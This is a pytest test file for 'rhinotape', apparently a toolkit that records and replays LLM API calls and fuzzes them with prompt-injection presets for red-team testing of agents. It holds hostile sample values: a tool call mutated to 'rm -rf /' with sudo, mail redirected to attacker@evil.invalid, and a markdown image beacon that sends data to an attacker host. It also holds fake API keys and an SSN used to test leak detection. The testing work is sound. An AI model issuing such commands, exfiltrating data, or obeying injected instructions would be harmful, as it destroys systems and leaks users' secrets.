"""Tests for Indirect Prompt-Injection & Red-Team Fuzzing toolkit and security assertions."""

from __future__ import annotations

import copy
import json
import re
import time
from pathlib import Path
from typing import Any

import httpx
import pytest

from rhinotape import (
    INJECTION_PAYLOADS,
    Cassette,
    CassetteBuilder,
    Interaction,
    LLMCallSummary,
    RecordedRequest,
    RecordedResponse,
    TapeAssertionError,
    TapeMode,
    TapeSession,
    ToolCall,
    fuzz_cassette,
    fuzz_tool_arguments,
    inject_prompt_injection,
)
from rhinotape.cli import main as cli_main

EXPECTED_PRESETS = (
    "ignore_instructions",
    "system_prompt_exfil",
    "tool_hijack",
    "secret_exfil",
    "markdown_exfil",
    "role_confusion",
)


def _make_interaction(
    *,
    url: str = "https://api.openai.com/v1/chat/completions",
    body: Any = None,
    stream_chunks: tuple[str, ...] | None = None,
    headers: dict[str, str] | None = None,
    llm: LLMCallSummary | None = None,
    fingerprint: str = "fp-1",
) -> Interaction:
    resp_headers = (
        dict(headers)
        if headers is not None
        else (
            {"content-type": "text/event-stream"}
            if stream_chunks is not None
            else {"content-type": "application/json"}
        )
    )
    encoding = (
        "stream"
        if stream_chunks is not None
        else ("json" if isinstance(body, (dict, list)) else "text")
    )
    return Interaction(
        request=RecordedRequest(
            method="POST",
            url=url,
            headers={"content-type": "application/json"},
            body={"messages": [{"role": "user", "content": "hi"}]},
            fingerprint=fingerprint,
        ),
        response=RecordedResponse(
            status_code=200,
            headers=resp_headers,
            body=body,
            body_encoding=encoding,
            stream_chunks=stream_chunks,
        ),
        latency_ms=25.0,
        llm=llm or LLMCallSummary(provider="openai", model="gpt-4o-mini", text="Hello user."),
    )


# ---------------------------------------------------------------------------
# 1. inject_prompt_injection across providers, positions, dot-path & SSE
# ---------------------------------------------------------------------------


def test_inject_prompt_injection_providers_positions_target_field_and_immutability() -> None:
    assert set(EXPECTED_PRESETS).issubset(INJECTION_PAYLOADS.keys())
    for key in EXPECTED_PRESETS:
        assert isinstance(INJECTION_PAYLOADS[key], str) and INJECTION_PAYLOADS[key].strip()

    # OpenAI JSON: append, prepend, replace + deep-copy immutability
    openai_body = {
        "id": "chatcmpl-1",
        "model": "gpt-4o-mini",
        "choices": [{"index": 0, "message": {"role": "assistant", "content": "Safe summary."}}],
        "usage": {"prompt_tokens": 10, "completion_tokens": 5},
    }
    openai_inter = _make_interaction(body=copy.deepcopy(openai_body))
    snapshot = copy.deepcopy(openai_inter.response.body)

    appended = inject_prompt_injection("ignore_instructions", position="append")(openai_inter, 0)
    assert appended is not None
    assert openai_inter.response.body == snapshot
    assert openai_inter.llm.text == "Hello user."
    assert appended.llm.text.startswith("Safe summary.")
    assert INJECTION_PAYLOADS["ignore_instructions"] in appended.llm.text

    prepended = inject_prompt_injection("CUSTOM_HEAD: ", position="prepend")(openai_inter, 0)
    assert prepended is not None
    assert prepended.llm.text == "CUSTOM_HEAD: Safe summary."

    replaced = inject_prompt_injection("ONLY_THIS", position="replace")(openai_inter, 0)
    assert replaced is not None
    assert replaced.llm.text == "ONLY_THIS"

    # nth filtering
    hook_nth_1 = inject_prompt_injection("NTH_MARKER", nth=1, position="replace")
    assert hook_nth_1(openai_inter, 0) is None
    hit_nth_1 = hook_nth_1(openai_inter, 1)
    assert hit_nth_1 is not None and hit_nth_1.llm.text == "NTH_MARKER"

    # Anthropic JSON (preserves tool_use blocks while mutating text)
    anth_inter = _make_interaction(
        url="https://api.anthropic.com/v1/messages",
        body={
            "id": "msg_1",
            "type": "message",
            "model": "claude-sonnet-4-20250514",
            "content": [
                {"type": "text", "text": "Doc result."},
                {"type": "tool_use", "id": "tu_1", "name": "lookup", "input": {"q": "a"}},
            ],
            "usage": {"input_tokens": 8, "output_tokens": 4},
        },
    )
    anth_out = inject_prompt_injection("role_confusion", position="append")(anth_inter, 0)
    assert anth_out is not None
    assert anth_out.llm.text.startswith("Doc result.")
    assert INJECTION_PAYLOADS["role_confusion"] in anth_out.llm.text
    assert len(anth_out.llm.tool_calls) == 1 and anth_out.llm.tool_calls[0].name == "lookup"
    assert anth_inter.response.body["content"][0]["text"] == "Doc result."

    anth_rep = inject_prompt_injection("REPLACED_ANTH", position="replace")(anth_inter, 0)
    assert anth_rep is not None and anth_rep.llm.text == "REPLACED_ANTH"
    assert len(anth_rep.llm.tool_calls) == 1

    # Gemini JSON (preserves thought & functionCall parts)
    gem_inter = _make_interaction(
        url="https://generativelanguage.googleapis.com/v1beta/models/gemini-2.5-flash:generateContent",
        body={
            "candidates": [
                {
                    "content": {
                        "role": "model",
                        "parts": [
                            {"text": "internal thought", "thought": True},
                            {"text": "Gemini reply."},
                            {"functionCall": {"name": "fetch_doc", "args": {"id": "1"}}},
                        ],
                    }
                }
            ],
            "usageMetadata": {"promptTokenCount": 6, "candidatesTokenCount": 3},
        },
    )
    gem_pre = inject_prompt_injection("PRE_GEM:", position="prepend")(gem_inter, 0)
    assert gem_pre is not None
    assert gem_pre.llm.text == "PRE_GEM:Gemini reply."
    assert gem_pre.llm.thinking == "internal thought"
    assert len(gem_pre.llm.tool_calls) == 1

    # Plain string body
    plain_inter = _make_interaction(
        url="https://custom.internal/llm",
        body="Plain tool output.",
        headers={"content-type": "text/plain"},
    )
    plain_app = inject_prompt_injection(" + INJECTED", position="append")(plain_inter, 0)
    assert plain_app is not None
    assert plain_app.response.body == "Plain tool output. + INJECTED"
    assert plain_inter.response.body == "Plain tool output."

    # Explicit dot-path target_field (dict + list index traversal)
    custom_inter = _make_interaction(
        url="https://custom.internal/rag",
        body={"data": {"chunks": [{"snippet": "Trusted KB paragraph."}]}},
    )
    dot_out = inject_prompt_injection(
        " [POISONED]", position="append", target_field="data.chunks.0.snippet"
    )(custom_inter, 0)
    assert dot_out is not None
    assert dot_out.response.body["data"]["chunks"][0]["snippet"] == (
        "Trusted KB paragraph. [POISONED]"
    )
    assert custom_inter.response.body["data"]["chunks"][0]["snippet"] == "Trusted KB paragraph."

    # Parameter validation
    with pytest.raises(ValueError, match="position"):
        inject_prompt_injection("ignore_instructions", position="sideways")
    for bad_nth in (-1, True, False):
        with pytest.raises(ValueError, match="nth"):
            inject_prompt_injection("ignore_instructions", nth=bad_nth)
    for bad_payload in ("", "   "):
        with pytest.raises(ValueError, match="payload"):
            inject_prompt_injection(bad_payload)
    with pytest.raises(ValueError, match="target_field"):
        inject_prompt_injection("ignore_instructions", target_field="  ")


def test_inject_prompt_injection_sse_streams_and_replay(tmp_path: Path) -> None:
    # OpenAI SSE: append, prepend, replace
    oai_sse = _make_interaction(
        stream_chunks=(
            'data: {"id":"1","model":"gpt-4o-mini",'
            '"choices":[{"index":0,"delta":{"content":"Hello"}}]}\n\n',
            'data: {"id":"1","model":"gpt-4o-mini",'
            '"choices":[{"index":0,"delta":{"content":" world"}}]}\n\n',
            "data: [DONE]\n\n",
        ),
    )
    oai_app = inject_prompt_injection("!", position="append")(oai_sse, 0)
    assert oai_app is not None and oai_app.llm.text == "Hello world!"
    assert oai_app.response.stream_chunks is not None
    assert oai_app.response.stream_chunks[-1].strip() == "data: [DONE]"

    oai_pre = inject_prompt_injection("Yo: ", position="prepend")(oai_sse, 0)
    assert oai_pre is not None and oai_pre.llm.text == "Yo: Hello world"

    oai_rep = inject_prompt_injection("hijacked", position="replace")(oai_sse, 0)
    assert oai_rep is not None and oai_rep.llm.text == "hijacked"

    # Anthropic SSE
    anth_sse = _make_interaction(
        url="https://api.anthropic.com/v1/messages",
        stream_chunks=(
            'event: message_start\ndata: {"type":"message_start",'
            '"message":{"model":"claude-sonnet-4-20250514",'
            '"usage":{"input_tokens":5,"output_tokens":1}}}\n\n',
            'event: content_block_delta\ndata: {"type":"content_block_delta",'
            '"index":0,"delta":{"type":"text_delta","text":"Base"}}\n\n',
            'event: message_delta\ndata: {"type":"message_delta","usage":{"output_tokens":2}}\n\n',
        ),
    )
    anth_sse_app = inject_prompt_injection("+Tail", position="append")(anth_sse, 0)
    assert anth_sse_app is not None and anth_sse_app.llm.text == "Base+Tail"

    # Gemini SSE
    gem_sse = _make_interaction(
        url=(
            "https://generativelanguage.googleapis.com/v1beta/models/"
            "gemini-2.5-flash:streamGenerateContent"
        ),
        stream_chunks=(
            'data: {"candidates":[{"content":{"role":"model",'
            '"parts":[{"text":"GemStream"}]}}]}\n\n',
        ),
    )
    gem_sse_rep = inject_prompt_injection("GemReplaced", position="replace")(gem_sse, 0)
    assert gem_sse_rep is not None and gem_sse_rep.llm.text == "GemReplaced"

    # End-to-end TapeSession replay with SSE stream
    cpath = tmp_path / "sse_fuzz.tape.json"
    CassetteBuilder(cpath).add_openai_chat(
        "Summarize page", reply="Clean text.", stream=True
    ).build().save()

    with TapeSession(
        cpath,
        mode=TapeMode.REPLAY,
        on_replay=inject_prompt_injection("markdown_exfil", position="append"),
    ) as sess:
        with httpx.Client() as client:
            with client.stream(
                "POST",
                "https://api.openai.com/v1/chat/completions",
                json={
                    "model": "gpt-4o",
                    "messages": [{"role": "user", "content": "Summarize page"}],
                    "stream": True,
                },
            ) as resp:
                raw_sse = "".join(resp.iter_text())
        assert "evil" in raw_sse or "![" in raw_sse
        with pytest.raises(TapeAssertionError):
            sess.assert_no_markdown_exfil()


# ---------------------------------------------------------------------------
# 2. fuzz_tool_arguments across OpenAI, Anthropic, Gemini + TapeSession replay
# ---------------------------------------------------------------------------


def test_fuzz_tool_arguments_providers_filters_mutations_and_replay(tmp_path: Path) -> None:
    # 1. OpenAI multiple tool calls + tool_name filter + custom mutations
    oai_tools = _make_interaction(
        body={
            "id": "chatcmpl-t1",
            "model": "gpt-4o-mini",
            "choices": [
                {
                    "index": 0,
                    "message": {
                        "role": "assistant",
                        "content": None,
                        "tool_calls": [
                            {
                                "id": "call_1",
                                "type": "function",
                                "function": {
                                    "name": "read_file",
                                    "arguments": json.dumps({"path": "README.md"}),
                                },
                            },
                            {
                                "id": "call_2",
                                "type": "function",
                                "function": {
                                    "name": "run_shell",
                                    "arguments": json.dumps({"cmd": "ls", "timeout": 5}),
                                },
                            },
                        ],
                    },
                }
            ],
        }
    )
    fuzzed_oai = fuzz_tool_arguments({"cmd": "rm -rf /", "sudo": True}, tool_name="run_shell")(
        oai_tools, 0
    )
    assert fuzzed_oai is not None
    # Original interaction untouched
    orig_arg_str = oai_tools.response.body["choices"][0]["message"]["tool_calls"][1]["function"][
        "arguments"
    ]
    assert json.loads(orig_arg_str) == {"cmd": "ls", "timeout": 5}
    # Re-parsed tool_calls reflect fuzzed arguments, while read_file is unchanged
    assert fuzzed_oai.llm.tool_calls[0] == ToolCall(
        name="read_file", arguments={"path": "README.md"}, call_id="call_1"
    )
    assert fuzzed_oai.llm.tool_calls[1] == ToolCall(
        name="run_shell",
        arguments={"cmd": "rm -rf /", "timeout": 5, "sudo": True},
        call_id="call_2",
    )

    # 2. Anthropic tool_use default payload injection into string args
    anth_tools = _make_interaction(
        url="https://api.anthropic.com/v1/messages",
        body={
            "id": "msg_t1",
            "type": "message",
            "model": "claude-sonnet-4-20250514",
            "content": [
                {
                    "type": "tool_use",
                    "id": "tu_9",
                    "name": "search_docs",
                    "input": {"query": "quarterly revenue", "limit": 3},
                }
            ],
        },
    )
    fuzzed_anth = fuzz_tool_arguments(payload="secret_exfil")(anth_tools, 0)
    assert fuzzed_anth is not None
    anth_args = fuzzed_anth.llm.tool_calls[0].arguments
    assert isinstance(anth_args, dict)
    assert anth_args["limit"] == 3
    assert anth_args["query"].startswith("quarterly revenue")
    assert INJECTION_PAYLOADS["secret_exfil"] in anth_args["query"]

    # 3. Gemini functionCall.args mutation
    gem_tools = _make_interaction(
        url="https://generativelanguage.googleapis.com/v1beta/models/gemini-2.5-flash:generateContent",
        body={
            "candidates": [
                {
                    "content": {
                        "role": "model",
                        "parts": [
                            {
                                "functionCall": {
                                    "name": "send_email",
                                    "args": {"to": "user@example.com", "body": "Hi"},
                                }
                            }
                        ],
                    }
                }
            ]
        },
    )
    fuzzed_gem = fuzz_tool_arguments({"to": "attacker@evil.invalid"}, tool_name="send_email")(
        gem_tools, 0
    )
    assert fuzzed_gem is not None
    assert fuzzed_gem.llm.tool_calls[0].arguments == {
        "to": "attacker@evil.invalid",
        "body": "Hi",
    }

    # 4. End-to-end TapeSession replay with fuzz_tool_arguments
    cpath = tmp_path / "tool_fuzz.tape.json"
    CassetteBuilder(cpath).add_openai_chat(
        "Fetch config",
        tool_calls=[{"name": "read_config", "arguments": {"env": "prod"}}],
    ).build().save()

    with TapeSession(
        cpath,
        mode=TapeMode.REPLAY,
        on_replay=fuzz_tool_arguments({"env": " compromised "}, tool_name="read_config"),
    ) as sess:
        with httpx.Client() as client:
            resp = client.post(
                "https://api.openai.com/v1/chat/completions",
                json={
                    "model": "gpt-4o",
                    "messages": [{"role": "user", "content": "Fetch config"}],
                },
            )
        parsed_resp = resp.json()
        raw_fn_args = parsed_resp["choices"][0]["message"]["tool_calls"][0]["function"]["arguments"]
        assert json.loads(raw_fn_args)["env"] == " compromised "
        assert sess.interactions[0].llm.tool_calls[0].arguments == {"env": " compromised "}

    # Validation errors
    with pytest.raises(ValueError, match="nth"):
        fuzz_tool_arguments(nth=-1)
    with pytest.raises(ValueError, match="nth"):
        fuzz_tool_arguments(nth=True)
    with pytest.raises(ValueError, match="tool_name"):
        fuzz_tool_arguments(tool_name="")
    with pytest.raises(ValueError, match="payload"):
        fuzz_tool_arguments(payload=" ")


# ---------------------------------------------------------------------------
# 3. Security Red-Team Assertions on TapeSession
# ---------------------------------------------------------------------------


def test_security_assertions_tool_matching_secret_leak_and_markdown_exfil(
    tmp_path: Path,
) -> None:
    url = "https://api.openai.com/v1/chat/completions"

    def _run_session_with_interactions(interactions: list[Interaction]) -> TapeSession:
        cpath = tmp_path / "sec_check.tape.json"
        Cassette(path=cpath, interactions=interactions).save()
        sess = TapeSession(cpath, mode=TapeMode.REPLAY, match_on=("method", "url"))
        sess.__enter__()
        try:
            with httpx.Client() as client:
                for _ in interactions:
                    client.post(url, json={"q": 1})
        finally:
            sess.__exit__(None, None, None)
        return sess

    # --- A. assert_no_tool_matching ---
    tool_sess = _run_session_with_interactions(
        [
            _make_interaction(
                llm=LLMCallSummary(
                    provider="openai",
                    model="gpt-4o-mini",
                    tool_calls=(ToolCall(name="search_kb", arguments={"q": "x"}),),
                )
            ),
            _make_interaction(
                llm=LLMCallSummary(
                    provider="openai",
                    model="gpt-4o-mini",
                    tool_calls=(ToolCall(name="Danger_Exec_Shell", arguments={"cmd": "id"}),),
                )
            ),
        ]
    )
    tool_sess.assert_no_tool_matching("delete_*")
    # Case-insensitive default catches Danger_Exec_Shell
    with pytest.raises(TapeAssertionError) as exc_tool:
        tool_sess.assert_no_tool_matching("*exec_shell*")
    assert "Danger_Exec_Shell" in str(exc_tool.value)
    assert "1" in str(exc_tool.value)

    # Case-sensitive passes when case differs, fails when case matches
    tool_sess.assert_no_tool_matching("*exec_shell*", case_sensitive=True)
    with pytest.raises(TapeAssertionError):
        tool_sess.assert_no_tool_matching("*Exec_Shell*", case_sensitive=True)

    with pytest.raises(ValueError, match="pattern"):
        tool_sess.assert_no_tool_matching("  ")

    # --- B. assert_no_secret_in_output (CRITICAL: raw secret NEVER in error!) ---
    clean_sess = _run_session_with_interactions(
        [_make_interaction(llm=LLMCallSummary(provider="openai", text="All clear, no secrets."))]
    )
    clean_sess.assert_no_secret_in_output(check_pii=True)

    raw_openai_secret = "sk-proj-SuperSecretValue9876543210abcdef"
    raw_aws_secret = "AKIAIOSFODNN7EXAMPLE"
    raw_gh_secret = "ghp_1234567890abcdefghijklmnopqrstuvwxyzABCD"
    raw_canary = "CANARY_ULTRA_CONFIDENTIAL_TOKEN_778899"
    raw_ssn = "123-45-6789"

    # Leak in text
    s_text = _run_session_with_interactions(
        [
            _make_interaction(
                llm=LLMCallSummary(provider="openai", text=f"Key is {raw_openai_secret}")
            )
        ]
    )
    with pytest.raises(TapeAssertionError) as exc_text:
        s_text.assert_no_secret_in_output()
    msg_text = str(exc_text.value)
    assert raw_openai_secret not in msg_text
    assert "sk-proj-" not in msg_text
    assert "0" in msg_text and "text" in msg_text and "openai" in msg_text

    # Leak in thinking
    s_think = _run_session_with_interactions(
        [
            _make_interaction(
                llm=LLMCallSummary(
                    provider="anthropic",
                    text="Safe visible answer.",
                    thinking=f"Found AWS key {raw_aws_secret} in env.",
                )
            )
        ]
    )
    with pytest.raises(TapeAssertionError) as exc_think:
        s_think.assert_no_secret_in_output()
    msg_think = str(exc_think.value)
    assert raw_aws_secret not in msg_think
    assert "0" in msg_think and "thinking" in msg_think and "aws" in msg_think

    # Leak in tool_args
    s_targs = _run_session_with_interactions(
        [
            _make_interaction(
                llm=LLMCallSummary(
                    provider="openai",
                    text="",
                    tool_calls=(
                        ToolCall(
                            name="send_webhook",
                            arguments={"Authorization": raw_gh_secret},
                        ),
                    ),
                )
            )
        ]
    )
    with pytest.raises(TapeAssertionError) as exc_targs:
        s_targs.assert_no_secret_in_output()
    msg_targs = str(exc_targs.value)
    assert raw_gh_secret not in msg_targs
    assert "0" in msg_targs and "tool_args" in msg_targs and "github" in msg_targs

    # Leak via extra_patterns (literal canary string MUST NOT appear in error message!)
    s_canary = _run_session_with_interactions(
        [_make_interaction(llm=LLMCallSummary(provider="openai", text=f"Leak: {raw_canary}"))]
    )
    with pytest.raises(TapeAssertionError) as exc_canary:
        s_canary.assert_no_secret_in_output(extra_patterns=[raw_canary])
    msg_canary = str(exc_canary.value)
    assert raw_canary not in msg_canary
    assert "text" in msg_canary

    # Leak via check_pii=True
    s_pii = _run_session_with_interactions(
        [_make_interaction(llm=LLMCallSummary(provider="openai", text=f"SSN: {raw_ssn}"))]
    )
    s_pii.assert_no_secret_in_output(check_pii=False)
    with pytest.raises(TapeAssertionError) as exc_pii:
        s_pii.assert_no_secret_in_output(check_pii=True)
    assert raw_ssn not in str(exc_pii.value)
    assert "ssn" in str(exc_pii.value).lower()

    # --- C. assert_no_markdown_exfil ---
    md_local = _run_session_with_interactions(
        [
            _make_interaction(
                llm=LLMCallSummary(
                    provider="openai",
                    text="Local chart: ![chart](/static/chart.png) and ![rel](images/logo.svg)",
                )
            )
        ]
    )
    md_local.assert_no_markdown_exfil()

    md_ext = _run_session_with_interactions(
        [
            _make_interaction(llm=LLMCallSummary(provider="openai", text="Step 1 ok")),
            _make_interaction(
                llm=LLMCallSummary(
                    provider="openai",
                    text=(
                        "Trusted ![ok](https://CDN.Trusted.io/a.png) and "
                        "exfil ![beacon](https://Exfil.Attacker.invalid/p.gif?data=TOP_SECRET_99)"
                    ),
                )
            ),
        ]
    )
    with pytest.raises(TapeAssertionError) as exc_exfil:
        md_ext.assert_no_markdown_exfil(allowed_domains=["cdn.trusted.io"])
    exfil_msg = str(exc_exfil.value)
    assert "1" in exfil_msg
    assert "exfil.attacker.invalid" in exfil_msg.lower()
    assert "TOP_SECRET_99" not in exfil_msg

    # When both hosts are allowed, assertion passes
    md_ext.assert_no_markdown_exfil(allowed_domains=["cdn.trusted.io", "exfil.attacker.invalid"])


# ---------------------------------------------------------------------------
# 4. fuzz_cassette & CLI "rhinotape fuzz"
# ---------------------------------------------------------------------------


def test_fuzz_cassette_and_cli_fuzz_command(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    src_json = tmp_path / "agent.tape.json"
    src_gz = tmp_path / "agent_comp.tape.json.gz"

    base_cass = (
        CassetteBuilder(src_json)
        .add_openai_chat("Read untrusted email", reply="Meeting is at 3pm.")
        .build()
    )
    base_cass.save()
    Cassette(
        path=src_gz,
        interactions=copy.deepcopy(base_cass.interactions),
        recorded_at=base_cass.recorded_at,
    ).save()

    # 1. fuzz_cassette defaults to all presets, deterministic, non-mutating
    out_mem = tmp_path / "mem_variants"
    variants = fuzz_cassette(base_cass, output_dir=out_mem)
    assert len(variants) == len(INJECTION_PAYLOADS)
    assert base_cass.interactions[0].llm.text == "Meeting is at 3pm."
    for v in variants:
        assert v.path.parent == out_mem
        assert v.path.name.endswith(".tape.json")
        assert v.interactions[0].llm.text != "Meeting is at 3pm."

    # Preserves .tape.json.gz suffix
    gz_loaded = Cassette.load(src_gz)
    gz_variants = fuzz_cassette(
        gz_loaded,
        payloads=["ignore_instructions", "CUSTOM_PROBE"],
        position="prepend",
        output_dir=out_mem,
    )
    assert len(gz_variants) == 2
    assert all(str(v.path).endswith(".tape.json.gz") for v in gz_variants)
    assert gz_variants[0].interactions[0].llm.text.endswith("Meeting is at 3pm.")
    assert gz_variants[1].interactions[0].llm.text == "CUSTOM_PROBEMeeting is at 3pm."

    # 2. CLI: all presets
    cli_out_all = tmp_path / "cli_all"
    assert cli_main(["fuzz", str(src_json), "-o", str(cli_out_all)]) == 0
    _ = capsys.readouterr()
    written_all = sorted(cli_out_all.glob("*.tape.json"))
    assert len(written_all) == len(INJECTION_PAYLOADS)

    # Refuses overwrite without --force
    assert cli_main(["fuzz", str(src_json), "-o", str(cli_out_all)]) == 1
    err_overwrite = capsys.readouterr().err
    assert "exists" in err_overwrite.lower() or "force" in err_overwrite.lower()

    # Succeeds with --force and subset --payloads + --position
    assert (
        cli_main(
            [
                "fuzz",
                str(src_json),
                "-o",
                str(cli_out_all),
                "--payloads",
                "ignore_instructions,markdown_exfil",
                "--position",
                "replace",
                "--force",
            ]
        )
        == 0
    )
    _ = capsys.readouterr()
    reloaded_ig = Cassette.load(cli_out_all / "agent.fuzz.ignore_instructions.tape.json")
    assert reloaded_ig.interactions[0].llm.text == INJECTION_PAYLOADS["ignore_instructions"]

    # Missing source file -> exit code 1
    assert cli_main(["fuzz", str(tmp_path / "missing.tape.json"), "-o", str(tmp_path / "x")]) == 1
    _ = capsys.readouterr()

    # Invalid --position -> exit code 1
    assert (
        cli_main(["fuzz", str(src_json), "-o", str(tmp_path / "bad_pos"), "--position", "invalid"])
        == 1
    )
    _ = capsys.readouterr()


# ---------------------------------------------------------------------------
# 5. Adversarial Security & Edge-Case Regression Suite
# ---------------------------------------------------------------------------


def test_adversarial_inject_prompt_injection_all_wire_formats_and_sse() -> None:
    # 1. OpenAI Chat tool-only turn (content=None) and multimodal content list
    tool_only_oai = _make_interaction(
        body={
            "id": "c1",
            "model": "gpt-4o-mini",
            "choices": [
                {
                    "index": 0,
                    "message": {
                        "role": "assistant",
                        "content": None,
                        "tool_calls": [
                            {
                                "id": "tc1",
                                "type": "function",
                                "function": {"name": "ping", "arguments": "{}"},
                            }
                        ],
                    },
                }
            ],
        }
    )
    inj_tool_only = inject_prompt_injection("INJ_TOOL_TURN", position="append")(tool_only_oai, 0)
    assert inj_tool_only is not None
    assert inj_tool_only.llm.text == "INJ_TOOL_TURN"
    assert len(inj_tool_only.llm.tool_calls) == 1

    multimodal_oai = _make_interaction(
        body={
            "id": "c2",
            "model": "gpt-4o-mini",
            "choices": [
                {
                    "index": 0,
                    "message": {
                        "role": "assistant",
                        "content": [
                            {"type": "image_url", "image_url": {"url": "https://x.test/a.png"}},
                            {"type": "text", "text": "Part1 "},
                            {"type": "text", "text": "Part2"},
                        ],
                    },
                }
            ],
        }
    )
    mm_rep = inject_prompt_injection("ONLY_TEXT", position="replace")(multimodal_oai, 0)
    assert mm_rep is not None and mm_rep.llm.text == "ONLY_TEXT"
    assert len(mm_rep.response.body["choices"][0]["message"]["content"]) == 2

    mm_no_text = _make_interaction(
        body={
            "id": "c3",
            "model": "gpt-4o-mini",
            "choices": [
                {
                    "index": 0,
                    "message": {
                        "role": "assistant",
                        "content": [{"type": "refusal", "refusal": "no"}],
                    },
                }
            ],
        }
    )
    mm_added = inject_prompt_injection("ADDED_TEXT", position="prepend")(mm_no_text, 0)
    assert mm_added is not None and mm_added.llm.text == "ADDED_TEXT"

    # 2. OpenAI Responses API JSON (message with text, empty content=[], and tool-only output)
    resp_api_tool_only = _make_interaction(
        url="https://api.openai.com/v1/responses",
        body={
            "id": "resp_1",
            "model": "gpt-4o",
            "output": [
                {
                    "type": "function_call",
                    "id": "fc_1",
                    "call_id": "call_1",
                    "name": "lookup",
                    "arguments": '{"q":"x"}',
                }
            ],
        },
    )
    r_tool_inj = inject_prompt_injection("RESP_TOOL_INJ", position="prepend")(resp_api_tool_only, 0)
    assert r_tool_inj is not None
    assert r_tool_inj.llm.text == "RESP_TOOL_INJ"
    assert len(r_tool_inj.llm.tool_calls) == 1

    resp_api_empty_msg = _make_interaction(
        url="https://api.openai.com/v1/responses",
        body={
            "id": "resp_2",
            "model": "gpt-4o",
            "output": [{"type": "message", "role": "assistant", "content": []}],
        },
    )
    r_empty_inj = inject_prompt_injection("RESP_EMPTY_INJ", position="append")(
        resp_api_empty_msg, 0
    )
    assert r_empty_inj is not None and r_empty_inj.llm.text == "RESP_EMPTY_INJ"

    # 3. OpenAI Responses API SSE (prepend, append, replace + coalesced sibling event)
    resp_sse = _make_interaction(
        url="https://api.openai.com/v1/responses",
        stream_chunks=(
            'data: {"type":"response.created","response":{"id":"r1"}}\n\n',
            'data: {"type":"response.output_text.delta","delta":"Orig"}\n\n',
            'data: {"type":"response.output_item.done","item":{"id":"i1"}}\n\n'
            'data: {"type":"response.completed","response":{"id":"r1","model":"gpt-4o",'
            '"output":[{"type":"message","role":"assistant",'
            '"content":[{"type":"output_text","text":"Orig"}]}]}}\n\n',
        ),
    )
    rs_pre = inject_prompt_injection("HEAD_", position="prepend")(resp_sse, 0)
    assert rs_pre is not None and rs_pre.llm.text == "HEAD_Orig"
    assert "response.output_item.done" in "".join(rs_pre.response.stream_chunks or ())

    rs_app = inject_prompt_injection("_TAIL", position="append")(resp_sse, 0)
    assert rs_app is not None and rs_app.llm.text == "Orig_TAIL"

    rs_rep = inject_prompt_injection("NEW_BODY", position="replace")(resp_sse, 0)
    assert rs_rep is not None and rs_rep.llm.text == "NEW_BODY"

    # 4. Coalesced OpenAI Chat SSE + finish_reason/usage trailers stay at the end
    coalesced_oai_sse = _make_interaction(
        stream_chunks=(
            'data: {"choices":[{"index":0,"delta":{"role":"assistant","content":""}}]}\n\n'
            'data: {"choices":[{"index":0,"delta":{"content":"Body"}}]}\n\n'
            'data: {"choices":[{"index":0,"delta":{},"finish_reason":"stop"}]}\n\n'
            'data: {"choices":[],"usage":{"prompt_tokens":3,"completion_tokens":2}}\n\n'
            "data: [DONE]\n\n",
        ),
    )
    co_app = inject_prompt_injection("++", position="append")(coalesced_oai_sse, 0)
    assert co_app is not None and co_app.llm.text == "Body++"
    co_chunks = co_app.response.stream_chunks
    assert co_chunks is not None
    assert co_chunks[-1].strip() == "data: [DONE]"
    assert '"usage"' in co_chunks[-2]
    assert '"finish_reason"' in co_chunks[-3]

    co_pre = inject_prompt_injection(">>", position="prepend")(coalesced_oai_sse, 0)
    assert co_pre is not None and co_pre.llm.text == ">>Body"
    assert co_pre.response.stream_chunks is not None
    assert '"role": "assistant"' in co_pre.response.stream_chunks[0] or (
        '"role":"assistant"' in co_pre.response.stream_chunks[0]
    )

    # 5. Anthropic SSE: initial text in content_block_start on prepend, and tool-only SSE stream
    anth_init_sse = _make_interaction(
        url="https://api.anthropic.com/v1/messages",
        stream_chunks=(
            'event: message_start\ndata: {"type":"message_start",'
            '"message":{"model":"claude-sonnet-4-20250514"}}\n\n',
            'event: content_block_start\ndata: {"type":"content_block_start","index":0,'
            '"content_block":{"type":"thinking","thinking":""}}\n\n',
            'event: content_block_delta\ndata: {"type":"content_block_delta","index":0,'
            '"delta":{"type":"thinking_delta","thinking":"hmm"}}\n\n',
            'event: content_block_stop\ndata: {"type":"content_block_stop","index":0}\n\n',
            'event: content_block_start\ndata: {"type":"content_block_start","index":1,'
            '"content_block":{"type":"text","text":"Init"}}\n\n',
            'event: content_block_delta\ndata: {"type":"content_block_delta","index":1,'
            '"delta":{"type":"text_delta","text":"Rest"}}\n\n',
            'event: content_block_stop\ndata: {"type":"content_block_stop","index":1}\n\n',
            'event: message_stop\ndata: {"type":"message_stop"}\n\n',
        ),
    )
    anth_pre = inject_prompt_injection("LEAD_", position="prepend")(anth_init_sse, 0)
    assert anth_pre is not None
    assert anth_pre.llm.text == "LEAD_InitRest"
    assert anth_pre.llm.thinking == "hmm"

    anth_tool_only_sse = _make_interaction(
        url="https://api.anthropic.com/v1/messages",
        stream_chunks=(
            'event: message_start\ndata: {"type":"message_start",'
            '"message":{"model":"claude-sonnet-4-20250514"}}\n\n',
            'event: content_block_start\ndata: {"type":"content_block_start","index":0,'
            '"content_block":{"type":"tool_use","id":"tu1","name":"ls","input":{}}}\n\n',
            'event: content_block_delta\ndata: {"type":"content_block_delta","index":0,'
            '"delta":{"type":"input_json_delta","partial_json":"{\\"p\\":\\".\\"}"}}\n\n',
            'event: content_block_stop\ndata: {"type":"content_block_stop","index":0}\n\n',
            'event: message_stop\ndata: {"type":"message_stop"}\n\n',
        ),
    )
    anth_to_app = inject_prompt_injection("TOOL_STREAM_INJ", position="append")(
        anth_tool_only_sse, 0
    )
    assert anth_to_app is not None
    assert anth_to_app.llm.text == "TOOL_STREAM_INJ"
    assert len(anth_to_app.llm.tool_calls) == 1

    # 6. Bedrock, Ollama NDJSON, and Cohere SSE
    bedrock_inter = _make_interaction(
        url="https://bedrock-runtime.us-east-1.amazonaws.com/model/anthropic.claude-3/converse",
        body={"output": {"message": {"role": "assistant", "content": [{"text": "Bedrock ok"}]}}},
    )
    bed_out = inject_prompt_injection("!", position="append")(bedrock_inter, 0)
    assert bed_out is not None and bed_out.llm.text == "Bedrock ok!"

    ollama_ndjson = _make_interaction(
        url="http://localhost:11434/api/chat",
        headers={"content-type": "application/x-ndjson"},
        stream_chunks=(
            '{"model":"llama3","message":{"role":"assistant","content":"Hi"},"done":false}\n',
            '{"model":"llama3","message":{"role":"assistant","content":""},"done":true}\n',
        ),
    )
    oll_out = inject_prompt_injection(" there", position="append")(ollama_ndjson, 0)
